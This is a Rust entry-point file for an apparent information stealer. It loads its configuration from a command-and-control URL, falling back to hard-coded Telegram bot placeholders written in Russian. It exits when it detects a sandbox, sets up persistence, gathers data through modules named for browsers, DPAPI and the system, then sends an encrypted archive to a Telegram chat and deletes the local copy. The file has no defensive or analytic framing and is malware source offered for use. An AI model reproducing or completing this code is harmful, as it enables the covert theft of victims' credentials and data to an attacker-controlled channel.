mod extractor;
mod archiver;
mod telegram;
mod persistence;
mod dpapi;
mod browser;
mod system;

use std::thread;
use std::time::Duration;

const FALLBACK_BOT_TOKEN: &str = "ТВОЙ_РЕЗЕРВНЫЙ_ТОКЕН_БОТА";
const FALLBACK_CHAT_ID: &str = "ТВОЙ_РЕЗЕРВНЫЙ_CHAT_ID";
const C2_CONFIG_URL: &str = "https://твой-домен.com/config.json";

#[derive(serde::Deserialize, Debug)]
struct Config {
    bot_token: String,
    chat_id: String,
}

fn fetch_config() -> Config {
    let client = reqwest::blocking::Client::builder()
        .user_agent("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36")
        .timeout(Duration::from_secs(5))
        .build()
        .unwrap_or_default();

    match client.get(C2_CONFIG_URL).send() {
        Ok(resp) => {
            if let Ok(config) = resp.json::<Config>() {
                return config;
            }
        }
        Err(_) => {}
    }
    Config {
        bot_token: FALLBACK_BOT_TOKEN.to_string(),
        chat_id: FALLBACK_CHAT_ID.to_string(),
    }
}

fn main() {
    thread::sleep(Duration::from_secs(3));

    if extractor::is_sandboxed() {
        std::process::exit(0);
    }

    let config = fetch_config();
    persistence::establish();

    thread::spawn(move || {
        let data = extractor::gather_all();
        if let Some(archive_path) = archiver::create_encrypted_zip(&data) {
            telegram::send_file(&config.bot_token, &config.chat_id, &archive_path);
            let _ = std::fs::remove_file(&archive_path);
        }
    });
}